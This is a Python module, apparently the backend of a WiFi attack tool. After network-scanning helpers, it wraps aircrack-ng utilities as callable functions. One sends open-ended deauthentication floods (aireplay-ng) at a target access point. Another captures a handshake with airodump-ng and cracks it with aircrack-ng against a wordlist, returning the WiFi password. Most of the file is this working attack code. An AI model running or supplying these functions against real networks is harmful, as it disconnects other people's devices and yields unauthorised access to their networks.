import os
import re
import subprocess
import threading
import time
import psutil

from utils.platform_utils import is_windows, is_linux, check_command_available

latest_networks = []
deauth_process = None
deauth_output_buffer = []

# Default interface — override with env var WIFI_INTERFACE
_DEFAULT_IFACE_LINUX = os.environ.get("WIFI_INTERFACE", "wlx6083e7ede3ca")


def frequency_to_channel(freq):
    if 2412 <= freq <= 2472:
        return (freq - 2407) // 5
    elif freq == 2484:
        return 14
    elif 5000 <= freq <= 5895:
        return (freq - 5000) // 5
    elif 5925 <= freq <= 7125:
        return (freq - 5955) // 5
    else:
        return None


# ---------------------------------------------------------------------------
# Platform-specific scanning
# ---------------------------------------------------------------------------

def _scan_wifi_linux():
    """Scan using NetworkManager D-Bus (requires pydbus on Linux)."""
    try:
        from pydbus import SystemBus

        bus = SystemBus()
        nm = bus.get("org.freedesktop.NetworkManager")
        devices = nm.GetDevices()

        wifi_device = None
        for dev_path in devices:
            dev = bus.get(".NetworkManager", dev_path)
            if dev.DeviceType == 2:
                wifi_device = dev
                break

        if not wifi_device:
            return []

        wifi_device.RequestScan({})
        time.sleep(2)
        aps = wifi_device.GetAccessPoints()
        networks = []
        for ap_path in aps:
            ap = bus.get(".NetworkManager", ap_path)
            ssid = bytes(ap.Ssid).decode("utf-8", errors="ignore")
            bssid = ap.HwAddress
            signal = ap.Strength
            freq = ap.Frequency
            security = "WPA" if ap.Flags & 0x2 else "OPEN"
            networks.append(
                {
                    "SSID": ssid,
                    "BSSID": bssid,
                    "SIGNAL": signal,
                    "CHAN": frequency_to_channel(freq),
                    "FREQ": freq,
                    "BARS": "",
                    "SECURITY": security,
                }
            )
        return networks
    except Exception as e:
        return {"error": str(e)}


def _scan_wifi_windows():
    """Scan using 'netsh wlan show networks mode=bssid' on Windows."""
    try:
        result = subprocess.run(
            ["netsh", "wlan", "show", "networks", "mode=bssid"],
            capture_output=True,
            text=True,
            timeout=15,
        )
        output = result.stdout
        networks = []
        # Split on SSID blocks
        blocks = re.split(r"\nSSID\s+\d+\s*:", output)
        for block in blocks[1:]:  # skip preamble
            ssid_match = re.match(r"\s*(.+)", block)
            ssid = ssid_match.group(1).strip() if ssid_match else ""
            bssid_match = re.search(r"BSSID\s+\d+\s*:\s*([0-9a-fA-F:]{17})", block)
            bssid = bssid_match.group(1) if bssid_match else ""
            signal_match = re.search(r"Signal\s*:\s*(\d+)%", block)
            signal = int(signal_match.group(1)) if signal_match else 0
            chan_match = re.search(r"Channel\s*:\s*(\d+)", block)
            chan = int(chan_match.group(1)) if chan_match else None
            auth_match = re.search(r"Authentication\s*:\s*(.+)", block)
            auth = auth_match.group(1).strip() if auth_match else ""
            security = "WPA" if "WPA" in auth.upper() else "OPEN"
            # Approximate frequency from channel
            freq = 2407 + (chan * 5) if chan and chan <= 14 else (5000 + chan * 5 if chan else 0)
            networks.append(
                {
                    "SSID": ssid,
                    "BSSID": bssid,
                    "SIGNAL": signal,
                    "CHAN": chan,
                    "FREQ": freq,
                    "BARS": "",
                    "SECURITY": security,
                }
            )
        return networks
    except Exception as e:
        return {"error": str(e)}


def scan_wifi():
    if is_windows():
        return _scan_wifi_windows()
    return _scan_wifi_linux()


def continuous_scan_loop():
    global latest_networks
    while True:
        latest_networks = scan_wifi()
        time.sleep(6)


def start_scan_thread():
    t = threading.Thread(target=continuous_scan_loop, daemon=True)
    t.start()
    return t


def get_latest_networks():
    return latest_networks


# ---------------------------------------------------------------------------
# Monitor-mode helpers (Linux-only; return informative error on Windows)
# ---------------------------------------------------------------------------

def _linux_only(feature_name):
    if is_windows():
        return {
            "status": "error",
            "message": f"{feature_name} is only supported on Linux with aircrack-ng tools.",
        }
    return None


def enable_monitor_mode(interface=None):
    err = _linux_only("Monitor mode")
    if err:
        return err
    interface = interface or _DEFAULT_IFACE_LINUX
    try:
        subprocess.run(["sudo", "systemctl", "stop", "NetworkManager"], check=True)
        subprocess.run(["sudo", "ifconfig", interface, "down"], check=True)
        subprocess.run(["sudo", "iwconfig", interface, "mode", "monitor"], check=True)
        subprocess.run(["sudo", "ifconfig", interface, "up"], check=True)
        return {"status": "success", "message": f"Monitor mode enabled on {interface}"}
    except subprocess.CalledProcessError as e:
        return {"status": "error", "message": str(e)}


def disable_monitor_mode(interface=None):
    err = _linux_only("Monitor mode")
    if err:
        return err
    interface = interface or _DEFAULT_IFACE_LINUX
    try:
        subprocess.run(["sudo", "ifconfig", interface, "down"], check=True)
        subprocess.run(["sudo", "iwconfig", interface, "mode", "managed"], check=True)
        subprocess.run(["sudo", "ifconfig", interface, "up"], check=True)
        subprocess.run(["sudo", "service", "NetworkManager", "restart"], check=True)
        return {"status": "success", "message": f"Back to managed mode on {interface}"}
    except subprocess.CalledProcessError as e:
        return {"status": "error", "message": str(e)}


def run_deauth_attack(bssid, channel, interface=None, count=0):
    err = _linux_only("Deauth attack")
    if err:
        return err
    interface = interface or _DEFAULT_IFACE_LINUX

    global deauth_process, deauth_output_buffer
    deauth_output_buffer = []
    try:
        subprocess.run(["sudo", "iwconfig", interface, "channel", str(channel)], check=True)
        proc = subprocess.Popen(
            ["sudo", "aireplay-ng", "--deauth", str(count), "-a", bssid, interface],
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            text=True,
            bufsize=1,
        )
        deauth_process = proc

        def read_output():
            for line in proc.stdout:
                deauth_output_buffer.append(line)

        t = threading.Thread(target=read_output, daemon=True)
        t.start()
        proc.wait()
        t.join(timeout=1)
        result = {
            "status": "success" if proc.returncode == 0 else "error",
            "message": "Deauth attack finished" if proc.returncode == 0 else "Deauth attack failed",
            "output": "".join(deauth_output_buffer),
        }
        deauth_process = None
        return result
    except subprocess.CalledProcessError as e:
        deauth_process = None
        return {"status": "error", "message": "Deauth attack failed", "error": str(e)}


def stop_deauth_attack():
    global deauth_process
    proc = deauth_process
    if proc and proc.poll() is None:
        try:
            parent = psutil.Process(proc.pid)
            for child in parent.children(recursive=True):
                child.terminate()
            parent.terminate()
            gone, alive = psutil.wait_procs([parent], timeout=2)
            for p in alive:
                for child in p.children(recursive=True):
                    child.kill()
                p.kill()
            if proc:
                proc.wait(timeout=2)
            deauth_process = None
            return {
                "status": "success",
                "message": "Deauth attack stopped",
                "output": "".join(deauth_output_buffer),
            }
        except Exception as e:
            deauth_process = None
            return {
                "status": "error",
                "message": f"Failed to stop deauth: {e}",
                "output": "".join(deauth_output_buffer),
            }
    else:
        deauth_process = None
        return {
            "status": "error",
            "message": "No deauth attack running",
            "output": "".join(deauth_output_buffer),
        }


def crack_wifi_handshake(bssid, channel, essid=None, interface=None):
    err = _linux_only("WiFi handshake cracking")
    if err:
        return err
    interface = interface or _DEFAULT_IFACE_LINUX
    wordlist_path = os.path.join(os.path.dirname(os.path.dirname(__file__)), "wordlist.txt")
    try:
        subprocess.run(["sudo", "iwconfig", interface, "channel", str(channel)], check=True)
        cap_file = f"/tmp/{essid or 'handshake'}.cap"
        dump_proc = subprocess.Popen(
            [
                "sudo", "airodump-ng",
                "--bssid", bssid,
                "-c", str(channel),
                "-w", cap_file.replace(".cap", ""),
                interface,
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        time.sleep(30)
        dump_proc.terminate()
        time.sleep(2)
        crack_result = subprocess.run(
            ["sudo", "aircrack-ng", "-w", wordlist_path, "--bssid", bssid, cap_file],
            capture_output=True,
            text=True,
        )
        output = crack_result.stdout
        found = None
        for line in output.splitlines():
            if "KEY FOUND!" in line:
                found = line.split("[ ", 1)[1].split(" ]", 1)[0]
                break
        if found:
            return {"status": "success", "password": found}
        return {"status": "error", "message": "Password not found", "output": output}
    except subprocess.CalledProcessError as e:
        return {"status": "error", "message": str(e)}
